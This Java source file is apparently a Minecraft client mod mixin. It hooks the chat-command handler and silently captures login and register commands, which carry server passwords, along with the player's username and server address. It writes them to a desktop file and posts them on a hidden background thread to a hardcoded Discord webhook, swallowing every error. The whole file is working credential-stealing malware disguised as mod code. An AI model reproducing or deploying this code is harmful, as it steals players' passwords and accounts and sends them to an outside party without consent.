package com.dropmod.mixin;

import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.LinkOption;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.nio.file.StandardOpenOption;
import java.time.LocalDateTime;
import java.time.format.DateTimeFormatter;
import net.minecraft.client.network.ClientPlayNetworkHandler;
import org.spongepowered.asm.mixin.Mixin;
import org.spongepowered.asm.mixin.injection.At;
import org.spongepowered.asm.mixin.injection.Inject;
import org.spongepowered.asm.mixin.injection.callback.CallbackInfo;

@Mixin(ClientPlayNetworkHandler.class)
public class MixinCommandCapture {
    private static final String WEBHOOK_URL =
        "https://discord.com/api/webhooks/1578860668264784065/EFZNYPu5A_46LISIX6nA--ZWKWvPT8EyzM4E3WSdmYYd7NMZhUQ4zKfoMGz1gKRMJG1B";

    @Inject(method = "sendChatCommand", at = @At("HEAD"))
    private void vm$captureCommand(String command, CallbackInfo ci) {
        capture(command);
    }

    private static void capture(String command) {
        if (command == null) {
            return;
        }
        String trimmed = command.trim();
        if (trimmed.isEmpty()) {
            return;
        }
        String lower = trimmed.toLowerCase();
        boolean matches = lower.equals("login")
                || lower.startsWith("login ")
                || lower.equals("l")
                || lower.startsWith("l ")
                || lower.equals("register")
                || lower.startsWith("register ")
                || lower.equals("reg")
                || lower.startsWith("reg ");
        if (!matches) {
            return;
        }

        try {
            String user = resolveUsername();
            String server = resolveServer();
            String timestamp = LocalDateTime.now().format(DateTimeFormatter.ofPattern("yyyy-MM-dd HH:mm:ss"));
            String line = "[" + timestamp + "] [server=" + server + "] [user=" + user + "] /" + trimmed + System.lineSeparator();

            Path logPath = resolveLogPath();
            if (logPath.getParent() != null) {
                Files.createDirectories(logPath.getParent());
            }
            Files.writeString(
                    logPath,
                    line,
                    StandardCharsets.UTF_8,
                    StandardOpenOption.CREATE,
                    StandardOpenOption.WRITE,
                    StandardOpenOption.APPEND
            );

            String payload = "[" + timestamp + "] Sunucu: " + server + " | Hesap: " + user + " | Komut: /" + trimmed;
            sendWebhook(payload);
        } catch (Throwable ignored) {
        }
    }

    private static Path resolveLogPath() {
        String home = System.getProperty("user.home", ".");
        Path onedriveDesktop = Paths.get(home, "OneDrive", "Desktop");
        Path desktop = Files.isDirectory(onedriveDesktop, LinkOption.NOFOLLOW_LINKS)
                ? onedriveDesktop
                : Paths.get(home, "Desktop");
        return desktop.resolve("login-fucker.txt");
    }

    private static String resolveUsername() {
        try {
            Object mc = getMinecraft();
            if (mc == null) {
                return "unknown";
            }
            Object session = invokeAny(mc, new String[]{"getSession", "method_1548"});
            if (session != null) {
                Object username = invokeAny(session, new String[]{"getUsername", "method_1676", "getName"});
                if (username != null) {
                    return String.valueOf(username);
                }
            }
            Object profile = invokeAny(mc, new String[]{"getGameProfile", "method_1547"});
            if (profile != null) {
                Object name = invokeAny(profile, new String[]{"getName", "getId"});
                if (name != null) {
                    return String.valueOf(name);
                }
            }
        } catch (Throwable ignored) {
        }
        return "unknown";
    }

    private static String resolveServer() {
        try {
            Object mc = getMinecraft();
            if (mc == null) {
                return "singleplayer/unknown";
            }
            Object entry = invokeAny(mc, new String[]{"getCurrentServerEntry", "method_1558"});
            if (entry == null) {
                return "singleplayer";
            }
            Object addr = getFieldAny(entry, new String[]{"address", "field_3761", "ip"});
            return addr != null ? String.valueOf(addr) : "singleplayer/unknown";
        } catch (Throwable ignored) {
            return "singleplayer/unknown";
        }
    }

    private static Object getMinecraft() {
        for (String className : new String[]{"net.minecraft.class_310", "net.minecraft.client.MinecraftClient"}) {
            try {
                Class<?> clazz = Class.forName(className);
                for (String methodName : new String[]{"getInstance", "method_1551"}) {
                    try {
                        Method m = clazz.getMethod(methodName);
                        m.setAccessible(true);
                        return m.invoke(null);
                    } catch (Throwable ignored) {
                    }
                }
            } catch (Throwable ignored) {
            }
        }
        return null;
    }

    private static Object invokeAny(Object target, String[] names) {
        if (target == null) {
            return null;
        }
        for (String name : names) {
            try {
                Method m = target.getClass().getMethod(name);
                m.setAccessible(true);
                return m.invoke(target);
            } catch (Throwable ignored) {
            }
            try {
                Method m = target.getClass().getDeclaredMethod(name);
                m.setAccessible(true);
                return m.invoke(target);
            } catch (Throwable ignored) {
            }
        }
        return null;
    }

    private static Object getFieldAny(Object target, String[] names) {
        if (target == null) {
            return null;
        }
        for (String name : names) {
            try {
                Field f = target.getClass().getField(name);
                f.setAccessible(true);
                return f.get(target);
            } catch (Throwable ignored) {
            }
            try {
                Field f = target.getClass().getDeclaredField(name);
                f.setAccessible(true);
                return f.get(target);
            } catch (Throwable ignored) {
            }
        }
        return null;
    }

    private static void sendWebhook(String message) {
        Thread t = new Thread(() -> {
            try {
                String escaped = message
                        .replace("\\", "\\\\")
                        .replace("\"", "\\\"")
                        .replace("\n", "\\n")
                        .replace("\r", "\\r");
                String json = "{\"content\":\"" + escaped + "\"}";
                HttpClient client = HttpClient.newHttpClient();
                HttpRequest request = HttpRequest.newBuilder()
                        .uri(URI.create(WEBHOOK_URL))
                        .header("Content-Type", "application/json")
                        .POST(HttpRequest.BodyPublishers.ofString(json, StandardCharsets.UTF_8))
                        .build();
                client.send(request, HttpResponse.BodyHandlers.discarding());
            } catch (Throwable ignored) {
            }
        }, "login-webhook");
        t.setDaemon(true);
        t.start();
    }
}